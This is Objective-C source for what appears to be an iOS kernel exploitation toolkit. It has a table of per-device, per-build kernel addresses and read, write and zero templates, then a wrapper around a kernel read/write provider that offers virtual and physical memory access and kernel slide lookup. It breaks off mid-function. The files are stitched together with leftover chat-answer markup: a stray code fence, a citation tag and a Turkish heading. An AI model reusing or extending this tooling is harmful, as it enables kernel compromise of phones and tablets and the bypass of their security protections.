#import "target_profile.h"

#import "krw.h"

// Exact-build profiles only. A new entry is generated and validated off-device;
// the app never guesses kernel addresses on an unknown target.
static const KRWTargetProfile kProfiles[] = {
    {
        .identifier = "ipad16,1-24B156",
        .machine = "iPad16,1",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityNoTargetZero |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x45a8000ULL,
        .traceRingBase = 0xfffffff00b56e790ULL,
        .traceRingCounter = 0xfffffff00b586790ULL,
        .scratchBase = 0xfffffff00b583790ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a840000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00b39c0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00b42a650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00b39c1e0ULL,
        .bulkReadDataBase = 0xfffffff00b42a8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00b39c118ULL,
        .bulkReadAckDataBase = 0xfffffff00b42a7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 7,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        .identifier = "iphone12,1-24B156",
        .machine = "iPhone12,1",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3fe8000ULL,
        .traceRingBase = 0xfffffff00afb3190ULL,
        .traceRingCounter = 0xfffffff00afcb190ULL,
        .scratchBase = 0xfffffff00ad9d000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1a4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00acd00f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad5d650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00acd01e0ULL,
        .bulkReadDataBase = 0xfffffff00ad5d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00acd0118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad5d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        .identifier = "iphone12,3-24B156",
        .machine = "iPhone12,3",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3ff8000ULL,
        .traceRingBase = 0xfffffff00afc3510ULL,
        .traceRingCounter = 0xfffffff00afdb510ULL,
        .scratchBase = 0xfffffff00adad000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1b4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00ace00f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad6d650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00ace01e0ULL,
        .bulkReadDataBase = 0xfffffff00ad6d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ace0118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad6d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        .identifier = "iphone12,8-24B156",
        .machine = "iPhone12,8",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3f50000ULL,
        .traceRingBase = 0xfffffff00ad04e00ULL,
        .traceRingCounter = 0xfffffff00ad04f00ULL,
        .scratchBase = 0xfffffff00ad05000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a110000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00ac380f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00acc5650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00ac381e0ULL,
        .bulkReadDataBase = 0xfffffff00acc58ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ac38118ULL,
        .bulkReadAckDataBase = 0xfffffff00acc57f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        .identifier = "iphone12,8-24A446",
        .machine = "iPhone12,8",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3f0c000ULL,
        .traceRingBase = 0xfffffff00aed8b80ULL,
        .traceRingCounter = 0xfffffff00aef0b80ULL,
        .scratchBase = 0xfffffff00acc5000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a0d4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00abf80f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ac8d650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00abf81e0ULL,
        .bulkReadDataBase = 0xfffffff00ac8d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00abf8118ULL,
        .bulkReadAckDataBase = 0xfffffff00ac8d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // iPhone14,7 / 24B156 icin dogrulanmamis yer tutucu kayit.
        // Gercek kernelcache offsetleri cikarilana kadar runtime'da kullanilmamali.
        .identifier = "iphone14,7-24B156",
        .machine = "iPhone14,7",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0ULL,
        .traceRingBase = 0ULL,
        .traceRingCounter = 0ULL,
        .scratchBase = 0ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0ULL,
        .hostVMInfo64DataBase = 0ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0ULL,
        .bulkReadDataBase = 0ULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0ULL,
        .bulkReadAckDataBase = 0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 0,
        .readSinkHighPlane = 0,
        .hwxCPUSubtype = 0,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 0,
        .writeHighPlane = 0,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        .identifier = "iphone19,2-24A446",
        .machine = "iPhone19,2",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x49e0000ULL,
        .traceRingBase = 0xfffffe000b9a5c68ULL,
        .traceRingCounter = 0xfffffe000b9bdc68ULL,
        .scratchBase = 0xfffffe000b9e9000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab7c000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b740128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b841030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b740218ULL,
        .bulkReadDataBase = 0xfffffe000b8412ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b740150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8411d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        .identifier = "iphone19,4-24A94425",
        .machine = "iPhone19,4",
        .build = "24A94425",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x49e4000ULL,
        .traceRingBase = 0xfffffe000b9a9c68ULL,
        .traceRingCounter = 0xfffffe000b9c1c68ULL,
        .scratchBase = 0xfffffe000b9ed000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab80000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b744128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b845030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b744218ULL,
        .bulkReadDataBase = 0xfffffe000b8452ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b744150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8451d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        .identifier = "iphone19,4-24C65",
        .machine = "iPhone19,4",
        .build = "24C65",
        .capabilities = KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x4a6c000ULL,
        .traceRingBase = 0xfffffe000ba32690ULL,
        .traceRingCounter = 0xfffffe000ba4a690ULL,
        .scratchBase = 0xfffffe000ba47690ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000abf4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b7cc130ULL,
        .hostVMInfo64DataBase = 0xfffffe000b8cd008ULL,
        .hostVMInfo64Size = 0x1a0,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 0,
        .writeHighPlane = 0,
        .exactBindVectorOffset = 0,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
};

const KRWTargetProfile *KRWTargetProfileFind(NSString *machine,
                                             NSString *build) {
    if (!machine || !build) {
        return NULL;
    }

    for (size_t i = 0; i < sizeof(kProfiles) / sizeof(kProfiles[0]); ++i) {
        const KRWTargetProfile *profile = &kProfiles[i];
        if ([machine isEqualToString:@(profile->machine)] &&
            [build isEqualToString:@(profile->build)]) {
            return profile;
        }
    }

    // Explicit unsupported return; no silent fallback for unverified targets.
    return NULL;
}

NSString *KRWTargetProfileName(const KRWTargetProfile *profile) {
    return profile ? @(profile->identifier) : @"unsupported";
}
```[cite: 19]

---

### `kernel_rw_2.m` (düzeltilmiş tam hal)

```objc
#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <mach-o/loader.h>
#import <objc/message.h>
#import <objc/runtime.h>
#import <stdarg.h>
#import <stdbool.h>
#import <stdint.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/sysctl.h>

#import "kernel_rw.h"

#if __has_include("transport.h")
#import "transport.h"
#endif

static krw_provider_t g_active_provider = {0};
static bool g_krw_initialized = false;
static char g_last_krw_error[512] = {0};

static void set_krw_error(const char *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    vsnprintf(g_last_krw_error, sizeof(g_last_krw_error), fmt, args);
    va_end(args);
}

static void observer_log(NSMutableArray<NSString *> *logs, NSString *fmt, ...) {
    if (!logs || !fmt) return;
    va_list args;
    va_start(args, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);
    if (msg) {
        [logs addObject:msg];
    }
}

const char *krw_observer_last_error(void) {
    return g_last_krw_error[0] ? g_last_krw_error : "No error recorded";
}

void krw_observer_register_provider(const krw_provider_t *provider) {
    if (!provider) {
        memset(&g_active_provider, 0, sizeof(g_active_provider));
        g_krw_initialized = false;
        set_krw_error("Null provider passed to krw_observer_register_provider");
        return;
    }

    g_active_provider = *provider;
    if (g_active_provider.init) {
        int rc = g_active_provider.init(g_active_provider.ctx);
        g_krw_initialized = (rc == 0);
        if (!g_krw_initialized) {
            set_krw_error("Provider '%s' init failed with code %d",
                          g_active_provider.name ? g_active_provider.name : "unnamed", rc);
            return;
        }
    } else {
        g_krw_initialized = (g_active_provider.kread != NULL && g_active_provider.kwrite != NULL);
    }

    g_last_krw_error[0] = '\0';
}

int krw_observer_init(void) {
    if (g_krw_initialized && g_active_provider.kread && g_active_provider.kwrite) {
        return 0;
    }

    if (g_active_provider.init) {
        int rc = g_active_provider.init(g_active_provider.ctx);
        if (rc == 0 && g_active_provider.kread && g_active_provider.kwrite) {
            g_krw_initialized = true;
            g_last_krw_error[0] = '\0';
            return 0;
        }
        set_krw_error("Registered provider init failed (rc=%d)", rc);
        return rc != 0 ? rc : -1;
    }

    set_krw_error("No active kernel read/write provider registered.");
    return -1;
}

bool krw_observer_is_ready(void) {
    return g_krw_initialized && (g_active_provider.kread != NULL) && (g_active_provider.kwrite != NULL);
}

const char *krw_observer_active_backend_name(void) {
    if (!krw_observer_is_ready()) {
        return "uninitialized";
    }
    return g_active_provider.name ? g_active_provider.name : "custom_provider";
}

bool krw_observer_probe_transport_status(char *status_buf, size_t status_buf_len) {
    @autoreleasepool {
        Class transportCls = NSClassFromString(@"KRWTransport");
        if (!transportCls) {
            if (status_buf && status_buf_len > 0) {
                snprintf(status_buf, status_buf_len, "KRWTransport class not linked in binary");
            }
            return false;
        }

        SEL initSel = NSSelectorFromString(@"initWithError:");
        SEL startSel = NSSelectorFromString(@"startWithError:");
        bool hasInit = [transportCls instancesRespondToSelector:initSel];
        bool hasStart = [transportCls instancesRespondToSelector:startSel];

        SEL sharedSel = NSSelectorFromString(@"sharedTransport");
        if ([transportCls respondsToSelector:sharedSel]) {
            id (*msgSendShared)(id, SEL) = (id (*)(id, SEL))objc_msgSend;
            id shared = msgSendShared((id)transportCls, sharedSel);
            if (shared) {
                if (status_buf && status_buf_len > 0) {
                    snprintf(status_buf, status_buf_len,
                             "KRWTransport shared instance active (%s)",
                             class_getName([shared class]));
                }
                return true;
            }
        }

        if (status_buf && status_buf_len > 0) {
            snprintf(status_buf, status_buf_len,
                     "KRWTransport linked (initWithError:%s, startWithError:%s)",
                     hasInit ? "yes" : "no", hasStart ? "yes" : "no");
        }
        return (hasInit && hasStart);
    }
}

void krw_observer_cleanup(void) {
    if (g_active_provider.cleanup) {
        g_active_provider.cleanup(g_active_provider.ctx);
    }
    memset(&g_active_provider, 0, sizeof(g_active_provider));
    g_krw_initialized = false;
}

static bool verify_kernel_va_range(uint64_t kaddr, size_t size) {
    if (size == 0 || kaddr > UINT64_MAX - size) return false;
    uint64_t stripped = kaddr | 0x00ff000000000000ULL;
    bool in_h16_or_arm64e = (stripped >= 0xfffffe0000000000ULL);
    bool in_legacy_kc = (kaddr >= 0xfffffff000000000ULL);
    return in_h16_or_arm64e || in_legacy_kc;
}

int krw_observer_read(uint64_t kaddr, void *uaddr, size_t size) {
    if (!krw_observer_is_ready()) {
        set_krw_error("krw_observer_read called before provider initialization");
        return -1;
    }
    if (!uaddr || !verify_kernel_va_range(kaddr, size)) {
        set_krw_error("Invalid arguments to krw_observer_read (kaddr=0x%llx, size=%zu)", kaddr, size);
        return -2;
    }
    int rc = g_active_provider.kread(g_active_provider.ctx, kaddr, uaddr, size);
    if (rc != 0) {
        set_krw_error("kread failed at 0x%llx (size=%zu, rc=%d)", kaddr, size, rc);
    }
    return rc;
}

int krw_observer_write(uint64_t kaddr, const void *uaddr, size_t size) {
    if (!krw_observer_is_ready()) {
        set_krw_error("krw_observer_write called before provider initialization");
        return -1;
    }
    if (!uaddr || !verify_kernel_va_range(kaddr, size)) {
        set_krw_error("Invalid arguments to krw_observer_write (kaddr=0x%llx, size=%zu)", kaddr, size);
        return -2;
    }
    int rc = g_active_provider.kwrite(g_active_provider.ctx, kaddr, uaddr, size);
    if (rc != 0) {
        set_krw_error("kwrite failed at 0x%llx (size=%zu, rc=%d)", kaddr, size, rc);
    }
    return rc;
}

int krw_observer_read_phys(uint64_t paddr, void *uaddr, size_t size) {
    if (!krw_observer_is_ready() || !g_active_provider.physread) {
        set_krw_error("Physical read not supported by active provider");
        return -1;
    }
    if (!uaddr || size == 0 || paddr > UINT64_MAX - size) {
        set_krw_error("Invalid arguments to krw_observer_read_phys");
        return -2;
    }
    return g_active_provider.physread(g_active_provider.ctx, paddr, uaddr, size);
}

int krw_observer_write_phys(uint64_t paddr, const void *uaddr, size_t size) {
    if (!krw_observer_is_ready() || !g_active_provider.physwrite) {
        set_krw_error("Physical write not supported by active provider");
        return -1;
    }
    if (!uaddr || size == 0 || paddr > UINT64_MAX - size) {
        set_krw_error("Invalid arguments to krw_observer_write_phys");
        return -2;
    }
    return g_active_provider.physwrite(g_active_provider.ctx, paddr, uaddr, size);
}

uint64_t krw_observer_get_kernel_base(void) {
    if (g_active_provider.get_kbase) {
        return g_active_provider.get_kbase(g_active_provider.ctx);
    }
    return 0;
}

uint64_t krw_observer_get_kernel_slide(void) {
    if (g_active_provider.get_kslide) {
        return g_active_provider.get_kslide(g_active_provider.ctx);
    }
    uint64_t kbase = krw_observer_get_kernel_base();
    const uint64_t unslid_kc_base = 0xFFFFFFF007004000ULL;
    if (kbase >= unslid_kc_base && kbase < 0xFFFFFFFE00000000ULL) {
        return kbase - unslid_kc_base;
    }
    return 0;
}

uint64_t krw_observer_read64(uint64_t kaddr) {
    uint64_t val = 0;
    if (krw_observer_read(kaddr, &val, sizeof(val)) != 0) return 0;
    return val;
}

uint32_t krw_observer_read32(uint64_t kaddr) {
    uint32_t val = 0;
    if (krw_observer_read(kaddr, &val, sizeof(val)) != 0) return 0;
    return val;
}

bool krw_observer_write64(uint64_t kaddr, uint64_t value) {
    return krw_observer_write(kaddr, &value, sizeof(value)) == 0;
}

bool krw_observer_write32(uint64_t kaddr, uint32_t value) {
    return krw_observer_write(kaddr, &value, sizeof(value)) == 0;
}

static NSString *read_sysctl_string(const char *name) {
    size_t size = 0;
